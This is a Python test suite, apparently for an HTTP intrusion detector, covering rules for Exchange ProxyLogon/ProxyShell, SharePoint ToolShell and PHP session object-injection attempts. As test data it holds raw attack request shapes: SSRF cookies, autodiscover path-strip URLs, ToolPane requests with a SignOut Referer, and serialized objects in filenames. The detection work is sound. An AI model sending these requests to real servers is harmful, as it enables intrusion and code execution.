        # appears in the URI. A legitimate Email value that happens to
        # match a leading path segment is the false positive this guards.
        ("an Email matching a leading path segment",
         b"/foo/autodiscover/autodiscover.json?Email=foo"),
        ("an Email of 'autodiscover', which strips to /autodiscover.json",
         b"/autodiscover/autodiscover.json?Email=autodiscover"),
        ("a single-character leading segment",
         b"/a/autodiscover/autodiscover.json?Email=a"),
        ("a value that does not strip at all",
         b"/autodiscover/autodiscover.json?Email=foo/autodiscover.json"),
    ]:
        raw = b"GET " + target + b" HTTP/1.1\r\nHost: e.corp\r\n\r\n"
        check(f"HTTP-087 silent on {label}", "HTTP-087" not in _excodes(raw))


def test_http_087_evidence():
    raw = (b"GET /autodiscover/autodiscover.json?@evil.corp/powershell/?"
           b"&Email=autodiscover/autodiscover.json%3F@evil.corp HTTP/1.1\r\n"
           b"Host: exch.corp\r\n\r\n")
    f = [x for x in _ex(raw) if x.code == "HTTP-087"][0]
    e = f.evidence
    check("HTTP-087 reports the routed path",
          e["routed_path"] == "/autodiscover/autodiscover.json")
    check("HTTP-087 reports the stripped back-end path",
          e["stripped_target"].lower().startswith("/powershell"))
    check("HTTP-087 flags the RCE stage", e["rce_stage"] is True)
    check("HTTP-087 digests the logon value",
          e["logon_value_digest"].startswith("sha256:"))
    check("HTTP-087 does not log the target by default", "payload" not in e)
    check("HTTP-087 explains the AbsolutePath/AbsoluteUri mismatch",
          "AbsolutePath" in e["note"] and "AbsoluteUri" in e["note"])
    check("HTTP-087 says attempt, not compromise", "attempt" in e["note"])


def test_http_087_authority_is_part_of_the_uri():
    """The strip runs over AbsoluteUri, so the authority is in scope.

    RemoveExplicitLogonFromUrlAbsoluteUri does an IndexOf over the whole
    absolute URI, authority included, and strips the FIRST occurrence. So a
    Host that itself contains the explicit-logon value changes which
    occurrence is removed, and therefore the verdict. Dropping the
    authority from the reconstruction looks harmless and is not: it turns
    this pair into two identical firings, the second of which is a false
    positive. The bite tier found that nothing here varied the Host.
    """
    target = b"/autodiscover/autodiscover.json?Email=autodiscover.json"
    fires = hw.exchange_logon_strip_verdict(target, b"exch.corp")
    check("HTTP-087: an ordinary Host leaves the first match in the path",
          fires is not None and fires["stripped_target"] == "/autodiscover")
    # the same target, with a Host that contains the value: the first
    # occurrence is now inside the authority, the strip lands there, and
    # the request is still on the autodiscover handler afterwards
    silent = hw.exchange_logon_strip_verdict(target, b"autodiscover.json")
    check("HTTP-087: a Host containing the logon value moves the match "
          "into the authority, and the rule stays silent", silent is None)
    # end to end, so the Host header really is the one being read
    def with_host(host):
        raw = (b"GET " + target + b" HTTP/1.1\r\nHost: " + host + b"\r\n\r\n")
        return "HTTP-087" in _excodes(raw)
    check("HTTP-087 end to end: fires with an ordinary Host",
          with_host(b"exch.corp"))
    check("HTTP-087 end to end: silent with the colliding Host",
          not with_host(b"autodiscover.json"))
    # and the scheme is part of it too: a needle that only matches once the
    # authority is dropped must not be found
    check("HTTP-087: the reconstruction keeps the scheme and authority",
          hw.exchange_logon_strip_verdict(
              b"/autodiscover/autodiscover.json?Email=exch.corp",
              b"exch.corp") is None)


def test_http_087_duplicate_email_is_comma_joined():
    """HttpUtility.ParseQueryString comma-joins duplicates - measured, not
    assumed, and held against Mono in the xcheck tier."""
    raw = (b"GET /autodiscover/autodiscover.json?@e.corp/&Email=a"
           b"&Email=autodiscover/autodiscover.json%3F@e.corp HTTP/1.1\r\n"
           b"Host: e\r\n\r\n")
    check("HTTP-087 evaluates each individual duplicate value",
          "HTTP-087" in _excodes(raw))
    f = [x for x in _ex(raw) if x.code == "HTTP-087"][0]
    check("HTTP-087 counts the duplicate values",
          f.evidence["explicit_logon_values"] == 2)


def _sp(target, referer=None, body=b"", method=b"POST", extra=b""):
    head = method + b" " + target + b" HTTP/1.1\r\nHost: sp.corp\r\n"
    if referer is not None:
        head += b"Referer: " + referer + b"\r\n"
    if body:
        head += (b"Content-Type: application/x-www-form-urlencoded\r\n"
                 b"Content-Length: " + str(len(body)).encode() + b"\r\n")
    else:
        head += b"Content-Length: 0\r\n"
    return head + extra + b"\r\n" + body


def test_http_088_positives():
    ts = _sp(b"/_layouts/15/ToolPane.aspx?DisplayMode=Edit",
             b"/_layouts/SignOut.aspx", b"MSOtlPn_DWP=markup")
    check("HTTP-088 fires on the original CVE-2025-49706 shape",
          "HTTP-088" in _excodes(ts))
    for label, target, referer in [
        ("the trailing-slash 53771 bypass",
         b"/_layouts/15/ToolPane.aspx/", b"/_layouts/SignOut.aspx"),
        ("the SANS-observed PathInfo form",
         b"/_layouts/15/ToolPane.aspx/lx?DisplayMode=Edit&lx=/ToolPane.aspx",
         b"/_layouts/SignOut.aspx"),
        ("the /_layouts/16/ hive",
         b"/_layouts/16/ToolPane.aspx?DisplayMode=Edit",
         b"/_layouts/SignOut.aspx"),
        ("the /_layouts/14/ hive",
         b"/_layouts/14/ToolPane.aspx", b"/_layouts/SignOut.aspx"),
        ("no hive segment at all",
         b"/_layouts/ToolPane.aspx", b"/_layouts/SignOut.aspx"),
        ("a lowercase target",
         b"/_layouts/15/toolpane.aspx", b"/_layouts/SignOut.aspx"),
        ("an uppercase target",
         b"/_LAYOUTS/15/TOOLPANE.ASPX", b"/_layouts/SignOut.aspx"),
        ("the ./SignOut.aspx Referer",
         b"/_layouts/15/ToolPane.aspx", b"/_layouts/./SignOut.aspx"),
        ("a dot-dot Referer",
         b"/_layouts/15/ToolPane.aspx", b"/_layouts/15/../SignOut.aspx"),
        ("an absolute-URL Referer",
         b"/_layouts/15/ToolPane.aspx",
         b"https://sharepoint.target.internal/_layouts/SignOut.aspx"),
        ("a backslash Referer",
         b"/_layouts/15/ToolPane.aspx", br"\_layouts\SignOut.aspx"),
        ("a %2e Referer", b"/_layouts/15/ToolPane.aspx",
         b"/_layouts/%2e/SignOut.aspx"),
        ("the 14 sign-out path",
         b"/_layouts/15/ToolPane.aspx", b"/_layouts/14/SignOut.aspx"),
        ("the 15 sign-out path",
         b"/_layouts/15/ToolPane.aspx", b"/_layouts/15/SignOut.aspx"),
        ("a case-variant Referer",
         b"/_layouts/15/ToolPane.aspx", b"/_LAYOUTS/15/signout.ASPX"),
        ("a Referer with a query and fragment",
         b"/_layouts/15/ToolPane.aspx",
         b"/_layouts/SignOut.aspx?ReturnUrl=%2f#x"),
        ("a GET rather than a POST",
         b"/_layouts/15/ToolPane.aspx", b"/_layouts/SignOut.aspx"),
    ]:
        raw = _sp(target, referer,
                  method=b"GET" if "GET" in label else b"POST")
        check(f"HTTP-088 fires on {label}", "HTTP-088" in _excodes(raw))


def test_http_088_negatives():
    for label, target, referer in [
        ("a sign-out Referer to init.js",
         b"/_layouts/15/init.js", b"/_layouts/SignOut.aspx"),
        ("a sign-out Referer to core.js",
         b"/_layouts/15/core.js", b"/_layouts/SignOut.aspx"),
        ("a sign-out Referer to theming.js",
         b"/_layouts/15/theming.js", b"/_layouts/SignOut.aspx"),
        ("a sign-out Referer to ScriptResource.axd",
         b"/ScriptResource.axd?d=x", b"/_layouts/SignOut.aspx"),
        ("a sign-out Referer to WebResource.axd",
         b"/WebResource.axd?d=x", b"/_layouts/SignOut.aspx"),
        ("a sign-out Referer to corev15.css",
         b"/_layouts/15/1033/styles/corev15.css", b"/_layouts/SignOut.aspx"),
        ("a sign-out Referer to favicon.ico",
         b"/_layouts/15/images/favicon.ico", b"/_layouts/SignOut.aspx"),
        ("a sign-out Referer back to SignOut.aspx itself",
         b"/_layouts/15/SignOut.aspx", b"/_layouts/SignOut.aspx"),
        # ordinary admin web-part editing
        ("ToolPane with an ordinary site Referer",
         b"/_layouts/15/ToolPane.aspx?DisplayMode=Edit",
         b"/sites/x/SitePages/Home.aspx"),
        ("ToolPane with a Referer on another SharePoint page",
         b"/_layouts/15/ToolPane.aspx", b"/_layouts/15/start.aspx"),
        # R2 territory: counted, never alerted
        ("a sign-out Referer to start.aspx",
         b"/_layouts/15/start.aspx", b"/_layouts/SignOut.aspx"),
        ("a sign-out Referer to viewlsts.aspx",
         b"/_layouts/15/viewlsts.aspx", b"/_layouts/SignOut.aspx"),
        # signout.aspx in the Referer's QUERY, not its path
        ("signout.aspx only in the Referer query",
         b"/_layouts/15/ToolPane.aspx",
         b"/sites/x/p.aspx?r=/_layouts/SignOut.aspx"),
        # toolpane.aspx not under _layouts
        ("ToolPane.aspx outside the _layouts hive",
         b"/_other/ToolPane.aspx", b"/_layouts/SignOut.aspx"),
        ("ToolPane.aspx deep under a site",
         b"/sites/x/_catalogs/ToolPane.aspx", b"/_layouts/SignOut.aspx"),
        # a lookalike filename
        ("a ToolPane lookalike name",
         b"/_layouts/15/ToolPane.aspx.bak", b"/_layouts/SignOut.aspx"),
        ("toolpane.aspx as a substring of a longer segment",
         b"/_layouts/15/MyToolPane.aspx", b"/_layouts/SignOut.aspx"),
    ]:
        raw = _sp(target, referer)
        check(f"HTTP-088 silent on {label}", "HTTP-088" not in _excodes(raw))
    check("HTTP-088 silent with no Referer at all",
          "HTTP-088" not in _excodes(_sp(b"/_layouts/15/ToolPane.aspx")))
    check("HTTP-088 silent with an empty Referer",
          "HTTP-088" not in _excodes(
              _sp(b"/_layouts/15/ToolPane.aspx", b"")))


def test_http_088_evidence():
    raw = _sp(b"/_layouts/15/ToolPane.aspx/lx?DisplayMode=Edit&lx=/ToolPane.aspx",
              b"https://sp.corp/_layouts/./SignOut.aspx",
              b"MSOtlPn_DWP=SECRETMARKER&MSOtlPn_Uri=/x",
              extra=b"Cookie: FedAuth=CREDENTIALMARKER\r\n")
    f = [x for x in _ex(raw) if x.code == "HTTP-088"][0]
    e = f.evidence
    check("HTTP-088 reports the canonical target path",
          e["target_path"] == "/_layouts/15/ToolPane.aspx/lx")
    check("HTTP-088 reports the handler path",
          e["handler_path"] == "/_layouts/15/ToolPane.aspx")
    check("HTTP-088 reports the canonical Referer path, host stripped",
          e["referer_path"] == "/_layouts/SignOut.aspx")
    check("HTTP-088 records that the Referer needed canonicalising",
          e["referer_canonicalised"] is True)
    check("HTTP-088 marks the PathInfo bypass form",
          e["pathinfo_suffix"] is True)
    check("HTTP-088 notes DisplayMode=Edit", e["display_mode_edit"] is True)
    check("HTTP-088 notes the DWP parameter", e["dwp_present"] is True)
    check("HTTP-088 records the body length", e["body_length"] > 0)
    check("HTTP-088 records the hive", e["hive"] == "15")
    check("HTTP-088 records that ToolPane is not allowlisted",
          e["allowlisted"] is False)
    blob = repr(e)
    check("HTTP-088 never logs the body", "SECRETMARKER" not in blob)
    check("HTTP-088 never logs FedAuth", "CREDENTIALMARKER" not in blob)
    check("HTTP-088 never logs the Referer host", "sp.corp" not in blob)
    check("HTTP-088 digests the body", e["body_digest"].startswith("sha256:"))
    check("HTTP-088 says every hit is an attempt",
          "attempt" in e["note"] and "patch state is not on the wire"
          in e["note"])
    cfg = hw.WatchConfig(log_attack_payload=True)
    f2 = [x for x in _ex(raw, cfg) if x.code == "HTTP-088"][0]
    check("HTTP-088 logs the body only when asked",
          "SECRETMARKER" in f2.evidence.get("payload", ""))
    check("HTTP-088 still withholds FedAuth when asked",
          "CREDENTIALMARKER" not in repr(f2.evidence))


def test_http_088_request_class():
    post = _sp(b"/_layouts/15/ToolPane.aspx", b"/_layouts/SignOut.aspx")
    get = _sp(b"/_layouts/15/ToolPane.aspx", b"/_layouts/SignOut.aspx",
              method=b"GET")
    fp = [x for x in _ex(post) if x.code == "HTTP-088"][0]
    fg = [x for x in _ex(get) if x.code == "HTTP-088"][0]
    check("HTTP-088 classes a POST critical",
          fp.evidence["request_class"] == "critical")
    check("HTTP-088 classes other methods high",
          fg.evidence["request_class"] == "high")


def test_http_088_r2_counter_only():
    """R2 is a counter, never an alert: administrators can extend the
    July 20 allowlist, so a sign-out Referer to some other page cannot be
    zero-FP."""
    w = hw.HttpWatch()
    for target in [b"/_layouts/15/start.aspx", b"/_layouts/15/viewlsts.aspx",
                   b"/_layouts/15/settings.aspx"]:
        out = w.feed("x", "10.0.0.5", "10.0.0.9", 80,
                     _sp(target, b"/_layouts/SignOut.aspx"), True, now=1.0)
        check(f"R2 never alerts on {target!r}",
              not any(f.code == "HTTP-088" for f in out))
    check("R2 counts the non-allowlisted sign-out referrals",
          w.stats["toolshell_signout_nonallowlisted"] == 3)
    # allowlisted resources are not even counted
    w2 = hw.HttpWatch()
    w2.feed("x", "10.0.0.5", "10.0.0.9", 80,
            _sp(b"/_layouts/15/init.js", b"/_layouts/SignOut.aspx"), True,
            now=1.0)
    check("R2 does not count allowlisted resources",
          w2.stats["toolshell_signout_nonallowlisted"] == 0)
    # and a non-.aspx is not counted either
    w3 = hw.HttpWatch()
    w3.feed("x", "10.0.0.5", "10.0.0.9", 80,
            _sp(b"/_layouts/15/custom.js", b"/_layouts/SignOut.aspx"), True,
            now=1.0)
    check("R2 only counts .aspx pages",
          w3.stats["toolshell_signout_nonallowlisted"] == 0)
    check("the July 20 allowlist is pinned at 12 entries",
          len(hw.SHAREPOINT_SIGNOUT_ALLOWLIST) == 12)
    check("ToolPane.aspx is not on the allowlist",
          not any(b"toolpane" in p for p in hw.SHAREPOINT_SIGNOUT_ALLOWLIST))


def test_exchange_sharepoint_dedup():
    """All three codes are attack-class, so they rate-limit per client."""
    for code in ("HTTP-086", "HTTP-087", "HTTP-088"):
        check(f"{code} is attack-class for dedup", code in hw.ATTACK_CODES)
    w = hw.HttpWatch()
    raw = _sp(b"/_layouts/15/ToolPane.aspx", b"/_layouts/SignOut.aspx")
    first = w.feed("a", "10.0.0.5", "10.0.0.9", 80, raw, True, now=1.0)
    second = w.feed("b", "10.0.0.5", "10.0.0.9", 80, raw, True, now=2.0)
    check("HTTP-088 reports the first hit",
          any(f.code == "HTTP-088" for f in first))
    check("HTTP-088 suppresses the repeat",
          not any(f.code == "HTTP-088" for f in second))
    check("HTTP-088 counts the suppression", w.stats["attacks_suppressed"] >= 1)
    # a different code on the same pair still reports
    third = w.feed("c", "10.0.0.5", "10.0.0.9", 80,
                   _cookie_req(b"X-BEResource=localhost/ecp/x.ecp#~1"),
                   True, now=3.0)
    check("dedup is per code, so HTTP-086 still reports",
          any(f.code == "HTTP-086" for f in third))


def test_exchange_sharepoint_registry():
    for code, tier, cves in [
        ("HTTP-086", "E", {"CVE-2021-26855"}),
        ("HTTP-087", "F", {"CVE-2021-34473", "CVE-2022-41040"}),
        ("HTTP-088", "E", {"CVE-2025-49706", "CVE-2025-53771"}),
    ]:
        d = hw.FINDING_REGISTRY[code]
        check(f"{code} is tier {tier}", d.tier == tier)
        check(f"{code} is critical", d.severity == "critical")
        check(f"{code} is exact-confidence", d.confidence == "exact")
        check(f"{code} carries its CVEs", set(d.cves) == cves)
    # the chained CVEs that are deliberately NOT walked
    for cve in ("CVE-2021-27065", "CVE-2021-31207", "CVE-2022-41082",
                "CVE-2022-41080", "CVE-2021-34523"):
        check(f"{cve} is recorded as deferred", cve in hw.DEFERRED_CVES)
    check("OWASSRF is deferred with a reason",
          len(hw.DEFERRED_CVES["CVE-2022-41080"]) > 20)
    check("CVE-2025-53770 is in the catalog as the chain terminus",
          hw.CVE_CATALOG["CVE-2025-53770"]["score"] == 9.8)



def test_exchange_sharepoint_h2c():
    """The three rules read only headers and the request line, so the h2c
    path runs them too.

    This is deliberate over-approximation, not a claimed shape: IIS
    supports HTTP/2 only over TLS and falls back to HTTP/1.1 in the clear,
    so an Exchange or SharePoint offload leg cannot be h2c. It costs
    nothing and covers a non-IIS front end or proxy in the path.
    """
    def drive_h2(fields, from_client=True):
        st = hw.H2ConnectionState("h2x", synced=True)
        blk = b"".join(_hpack_literal(n, v) for n, v in fields)
        return st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                   hw.FLAG_END_HEADERS, 1, blk)],
                       from_client=from_client, now=1.0)

    # --- HTTP-086 over decoded HPACK
    out = drive_h2([(b":method", b"POST"), (b":path", b"/ecp/favicon.ico"),
                    (b":authority", b"exch.corp"),
                    (b"cookie", b"X-BEResource=@backend.example.local:444"
                                b"/ecp/proxyLogon.ecp#~1941962753")])
    check("HTTP-086 h2c: fires on a decoded cookie field",
          "HTTP-086" in codes(out))
    hit = [f for f in out if f.code == "HTTP-086"]
    check("HTTP-086 h2c: reports the injected path",
          hit and hit[0].evidence["target_path"] == "/ecp/proxyLogon.ecp")
    out = drive_h2([(b":method", b"GET"), (b":path", b"/owa/x.js"),
                    (b"cookie", b"X-BEResource=EXCH01~1942062522")])
    check("HTTP-086 h2c: silent on a legitimate back-end cookie",
          "HTTP-086" not in codes(out))

    # --- HTTP-087 over decoded HPACK
    out = drive_h2([(b":method", b"GET"), (b":authority", b"exch.corp"),
                    (b":path", b"/autodiscover/autodiscover.json?@evil.corp/?"
                               b"&Email=autodiscover/autodiscover.json%3F"
                               b"@evil.corp")])
    check("HTTP-087 h2c: fires on the strip construct in :path",
          "HTTP-087" in codes(out))
    out = drive_h2([(b":method", b"GET"), (b":authority", b"exch.corp"),
                    (b":path", b"/autodiscover/autodiscover.json?Email="
                               b"user@contoso.com&Protocol=ActiveSync")])
    check("HTTP-087 h2c: silent on a legitimate autodiscover request",
          "HTTP-087" not in codes(out))

    # --- HTTP-088 over decoded HPACK, with the body honestly absent
    out = drive_h2([(b":method", b"POST"), (b":authority", b"sp.corp"),
                    (b":path", b"/_layouts/15/ToolPane.aspx?DisplayMode=Edit"),
                    (b"referer", b"/_layouts/./SignOut.aspx")])
    check("HTTP-088 h2c: fires on :path plus a decoded referer",
          "HTTP-088" in codes(out))
    hit = [f for f in out if f.code == "HTTP-088"]
    e = hit[0].evidence if hit else {}
    check("HTTP-088 h2c: canonicalises the referer from HPACK",
          e.get("referer_path") == "/_layouts/SignOut.aspx")
    # DATA frames reach no body sink, so the body attributes must say
    # "not seen" rather than reading as a negative
    check("HTTP-088 h2c: says outright that the body was not visible",
          e.get("body_visible") is False)
    check("HTTP-088 h2c: dwp_present is null, not False",
          e.get("dwp_present") is None)
    check("HTTP-088 h2c: body_length is null, not 0",
          e.get("body_length") is None)
    check("HTTP-088 h2c: no body digest is claimed",
          e.get("body_digest") is None)
    out = drive_h2([(b":method", b"GET"), (b":authority", b"sp.corp"),
                    (b":path", b"/_layouts/15/init.js"),
                    (b"referer", b"/_layouts/SignOut.aspx")])
    check("HTTP-088 h2c: silent on an allowlisted resource",
          "HTTP-088" not in codes(out))

    # --- the server direction is not a request, so none of them run
    out = drive_h2([(b":status", b"200"),
                    (b"cookie", b"X-BEResource=localhost/ecp/x.ecp#~1")],
                   from_client=False)
    check("the Exchange rules do not run on the server direction",
          not ({"HTTP-086", "HTTP-087", "HTTP-088"} & set(codes(out))))

    # --- and end to end through the analyzer over h2c prior knowledge
    w = hw.HttpWatch()
    w.feed("e2eх", "10.0.0.1", "10.0.0.2", 8080, hw.H2_PREFACE, True, now=1.0)
    blk = (_hpack_literal(b":method", b"POST")
           + _hpack_literal(b":authority", b"sp.corp")
           + _hpack_literal(b":path", b"/_layouts/15/ToolPane.aspx/")
           + _hpack_literal(b"referer", b"/_layouts/SignOut.aspx"))
    frame = _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1, blk)
    out = w.feed("e2eх", "10.0.0.1", "10.0.0.2", 8080, frame, True, now=1.0)
    check("HTTP-088 h2c: reaches the analyzer end to end",
          "HTTP-088" in codes(out))

    # --- the HTTP/1.x path still reports the body, so the refactor did not
    #     quietly turn body_visible off everywhere
    one = _ex(_sp(b"/_layouts/15/ToolPane.aspx", b"/_layouts/SignOut.aspx",
                  b"MSOtlPn_DWP=x"))
    f1 = [f for f in one if f.code == "HTTP-088"][0]
    check("HTTP-088 over HTTP/1.x still sees the body",
          f1.evidence["body_visible"] is True
          and f1.evidence["dwp_present"] is True
          and f1.evidence["body_length"] > 0)



# ---------------------------------------------------------------------------
# HTTP-089: phpAfterShell. Every case here is a measurement against real
# PHP 8.3.6 (php -S, upload progress on, cleanup off, session file read
# back), not a reading of a spec.
# ---------------------------------------------------------------------------
def _php_codes(parts, **kw):
    return {f.code for f in _ex(_php_multipart(parts, **kw))}


def _php_find(parts, **kw):
    for f in _ex(_php_multipart(parts, **kw)):
        if f.code == "HTTP-089":
            return f
    return None


def test_php_disposition_params():
    """The PHP profile of Content-Disposition decoding, measured.

    Two divergences from httpwatch's generic parse_content_type, and each
    one is a route the generic decoder gets wrong: PHP takes the LAST
    duplicate where the generic decoder takes the first, and PHP does not
    see a parameter with OWS before its '=' where the generic decoder
    accepts it.
    """
    P = hw.php_disposition_params
    params, meta = P(b'form-data; name="f1"; filename="a.txt"')
    check("php params: the simple case",
          params[b"name"] == b"f1" and params[b"filename"] == b"a.txt")
    # quoting: both " and ' quote, and backslash escapes inside
    check("php params: backslash-escaped quotes unescape",
          P(b'form-data; filename="x|O:8:\\"stdClass\\":0:{}"')[0][b"filename"]
          == b'x|O:8:"stdClass":0:{}')
    check("php params: a single-quoted value is a quoted value",
          P(b"form-data; filename='x|O:8:\"stdClass\":0:{}'")[0][b"filename"]
          == b'x|O:8:"stdClass":0:{}')
    # unquoted values end at ';', space or tab - measured
    check("php params: an unquoted value",
          P(b"form-data; filename=a.txt")[0][b"filename"] == b"a.txt")
    check("php params: an unquoted value ends at a semicolon",
          P(b"form-data; filename=a.txt; name=f1")[0][b"filename"] == b"a.txt")
    check("php params: an unquoted value ends at a space",
          P(b"form-data; filename=x| O:8")[0][b"filename"] == b"x|")
    # case folding on parameter names
    check("php params: parameter names fold case",
          P(b'form-data; FILENAME="a.txt"')[0][b"filename"] == b"a.txt")
    # the LAST duplicate wins
    check("php params: the last duplicate filename wins",
          P(b'form-data; filename="first"; filename="second"')[0][b"filename"]
          == b"second")
    check("php params: the last duplicate name wins",
          P(b'form-data; name="a"; name="b"')[0][b"name"] == b"b")
    check("php params: duplicates are counted",
          P(b'form-data; filename="a"; filename="b"')[1]["duplicates"] == 1)
    # OWS before '=' - PHP does not see the parameter
    for disp in (b'form-data; filename ="a.txt"',
                 b'form-data; filename\t="a.txt"',
                 b'form-data; filename = "a.txt"'):
        params, meta = P(disp)
        check(f"php params: OWS before '=' hides the parameter {disp!r}",
              b"filename" not in params and meta["ows_before_eq"] >= 1)
    # OWS after '=' is fine, and so is any amount after ';'
    check("php params: OWS after '=' is accepted",
          P(b'form-data; filename= "a.txt"')[0][b"filename"] == b"a.txt")
    check("php params: no space after ';' is accepted",
          P(b'form-data; name="f";filename="a.txt"')[0][b"filename"] == b"a.txt")
    check("php params: extra space after ';' is accepted",
          P(b'form-data; name="f";   filename="a.txt"')[0][b"filename"]
          == b"a.txt")
    # a quoted semicolon stays in the value
    check("php params: a semicolon inside quotes is part of the value",
          P(b'form-data; filename="a;b.txt"')[0][b"filename"] == b"a;b.txt")
    # RFC 2231 is ignored entirely
    params, meta = P(b"form-data; filename=\"d.txt\"; filename*=UTF-8''x%7Cy")
    check("php params: filename* is ignored, not preferred",
          params[b"filename"] == b"d.txt" and meta["rfc2231_ignored"] == 1)
    check("php params: an empty value is empty, not absent",
          P(b'form-data; filename=""')[0][b"filename"] == b"")


def test_php_object_header():
    """The matcher mirrors PHP's unserializer, including the exact length."""
    H = hw.php_object_header
    hit = H(b'x|O:8:"stdClass":0:{}')
    check("php object: the canonical header matches",
          hit and hit["class_name"] == "stdClass" and hit["kind"] == "O")
    check("php object: the C: variant matches",
          (H(b'x|C:11:"ArrayObject":21:{x:i:0;a:0:{};m:a:0:{}}') or {})
          .get("class_name") == "ArrayObject")
    check("php object: a namespaced class matches",
          (H(b'x|O:7:"Foo\\Bar":0:{}') or {}).get("class_name") == "Foo\\Bar")
    # the exact-length requirement is what rejects these
    check("php object: a length longer than the name is rejected",
          H(b'x|O:12:"draft":0:{}') is None)
    check("php object: a truncated header is rejected",
          H(b'x|O:12:"draft') is None)
    check("php object: a length shorter than the name is rejected",
          H(b'x|O:3:"stdClass":0:{}') is None)
    # spellings PHP's unserializer was measured to reject
    check("php object: lowercase o: is rejected",
          H(b'x|o:8:"stdClass":0:{}') is None)
    check("php object: a space after the colon is rejected",
          H(b'x|O: 8:"stdClass":0:{}') is None)
    check("php object: a class name containing '\"; is rejected",
          H(b'x|O:12:"std";Class":0:{}') is None)
    check("php object: a class name must not start with a digit",
          H(b'x|O:3:"1ab":0:{}') is None)
    # the '+' spelling: matched, but reported as not accepted by the
    # measured branch, because the finding is DELIVERY not deserialization
    plus = H(b'x|O:+8:"stdClass":0:{}')
    check("php object: the plus-length spelling is matched",
          plus is not None and plus["plus_length_form"] is True)
    check("php object: the plus spelling is flagged as not accepted",
          plus is not None and plus["spelling_accepted"] is False)
    check("php object: a canonical spelling is flagged accepted",
          hit is not None and hit["spelling_accepted"] is True)
    # ordinary filenames
    for benign in (b"a.txt", b"rapport final.pdf", b"a|b:c.txt",
                   b"\xc3\xa9t\xc3\xa9 r\xc3\xa9sum\xc3\xa9.pdf",
                   b'quote".txt', b"O:notanumber", b"O::", b"C:",
                   b"C:\\Users\\me\\report.docx"):
        check(f"php object: silent on the benign filename {benign!r}",
              H(benign) is None)


def test_http_089_positives():
    """The shapes real PHP was measured to store."""
    for label, disp in [
        ("escaped quotes", _php_payload_disp()),
        ("a single-quoted value",
         b"name=\"f1\"; filename='x|" + PHP_OBJ + b"'"),
        ("an unquoted value", b'name="f1"; filename=x|' + PHP_OBJ),
        ("uppercase parameter names",
         b'NAME="f1"; FILENAME="x|' + PHP_OBJ_ESC + b'"'),
        ("a full path kept whole",
         b'name="f1"; filename="dir/sub\\\\x|' + PHP_OBJ_ESC + b'"'),
        ("a semicolon inside the quoted value",
         b'name="f1"; filename="a;b|' + PHP_OBJ_ESC + b'"'),
        ("OWS after the equals",
         b'name="f1"; filename= "x|' + PHP_OBJ_ESC + b'"'),
        ("the last duplicate carrying the payload",
         b'name="f1"; filename="ok.txt"; filename="x|' + PHP_OBJ_ESC + b'"'),
        ("no name parameter at all",
         b'filename="x|' + PHP_OBJ_ESC + b'"'),
        ("name after filename",
         b'filename="x|' + PHP_OBJ_ESC + b'"; name="f1"'),
        ("the C: variant",
         b'name="f1"; filename="x|C:11:\\"ArrayObject\\":21:'
         b'{x:i:0;a:0:{};m:a:0:{}}"'),
        ("a namespaced class",
         b'name="f1"; filename="x|O:7:\\"Foo\\\\Bar\\":0:{}"'),
    ]:
        check(f"HTTP-089 fires on {label}",
              "HTTP-089" in _php_codes([_php_prog(), _php_file(disp)]))
    # a FILE part's field name is stored too (measured), which settles the
    # discrepancy with the public write-up in PHP's favour
    check("HTTP-089 fires on a file part's field name",
          "HTTP-089" in _php_codes([
              _php_prog(),
              _php_file(b'name="g|' + PHP_OBJ_ESC + b'"; filename="b.txt"')]))
    # an obs-folded Content-Disposition, which PHP joins
    check("HTTP-089 fires on an obs-folded disposition",
          "HTTP-089" in _php_codes([
              _php_prog(),
              (b'Content-Disposition: form-data;\r\n name="f1";\r\n '
               b'filename="x|' + PHP_OBJ_ESC + b'"', b"d")]))
    # the payload in a later file part
    check("HTTP-089 fires with the payload in a second file part",
          "HTTP-089" in _php_codes([
              _php_prog(),
              _php_file(b'name="f0"; filename="ok.txt"'),
              _php_file(_php_payload_disp())]))


def test_http_089_negatives():
    """The shapes PHP was measured NOT to store, or not to accept."""
    for label, disp in [
        ("an ordinary filename", b'name="f1"; filename="a.txt"'),
        ("a unicode filename",
         b'name="f1"; filename="\xc3\xa9t\xc3\xa9 r\xc3\xa9sum\xc3\xa9.pdf"'),
        ("a Windows path", b'name="f1"; filename="C:\\\\Users\\\\me\\\\r.docx"'),
        ("pipes and colons alone", b'name="f1"; filename="a|b:c.txt"'),
        ("OWS before the equals",
         b'name="f1"; filename ="x|' + PHP_OBJ_ESC + b'"'),
        ("the payload only in filename*",
         b'name="f1"; filename="dummy.txt"; filename*=UTF-8\'\'x%7CO%3A8'
         b'%3A%22stdClass%22%3A0%3A%7B%7D'),
        ("lowercase o:",
         b'name="f1"; filename="x|o:8:\\"stdClass\\":0:{}"'),
        ("a length mismatch",
         b'name="f1"; filename="x|O:12:\\"draft\\":0:{}"'),
        ("a truncated header", b'name="f1"; filename="x|O:12:\\"draft'),
        ("a space after the colon",
         b'name="f1"; filename="x|O: 8:\\"stdClass\\":0:{}"'),
        ("a class name with a quote-semicolon",
         b'name="f1"; filename="x|O:12:\\"std\\";Class\\":0:{}"'),
        ("the benign duplicate winning",
         b'name="f1"; filename="x|' + PHP_OBJ_ESC + b'"; filename="ok.txt"'),
    ]:
        check(f"HTTP-089 silent on {label}",
              "HTTP-089" not in _php_codes([_php_prog(), _php_file(disp)]))
    # the progress token cannot carry the record: a '|' in it makes the
    # whole session write fail (measured)
    check("HTTP-089 silent on a record in the progress token",
          "HTTP-089" not in _php_codes([
              _php_prog(value=b"t|" + PHP_OBJ),
              _php_file(b'name="f1"; filename="c.txt"')]))
    # part BODIES are never scanned: a legitimate serialized-file upload
    # carries exactly these tokens, and PHP stores no file contents in the
    # session
    for label, content in [
        ("a WXR export",
         b'<wp:meta_value>a:1:{s:4:"evil";O:8:"stdClass":0:{}}</wp:meta_value>'),
        ("a PHP-serialized file", b'O:8:"stdClass":0:{}'),
        ("a serialized array", b'a:2:{i:0;s:3:"abc";i:1;O:8:"stdClass":0:{}}'),
    ]:
        check(f"HTTP-089 never scans part bodies: {label}",
              "HTTP-089" not in _php_codes([
                  _php_prog(),
                  _php_file(b'name="f1"; filename="export.xml"', content)]))
    # not multipart at all
    body = b"f=x%7CO%3A8%3A%22stdClass%22%3A0%3A%7B%7D"
    raw = (b"POST /s.php HTTP/1.1\r\nHost: x\r\n"
           b"Content-Type: application/x-www-form-urlencoded\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
    check("HTTP-089 is multipart-only",
          "HTTP-089" not in {f.code for f in _ex(raw)})


def test_http_089_storage_precondition():
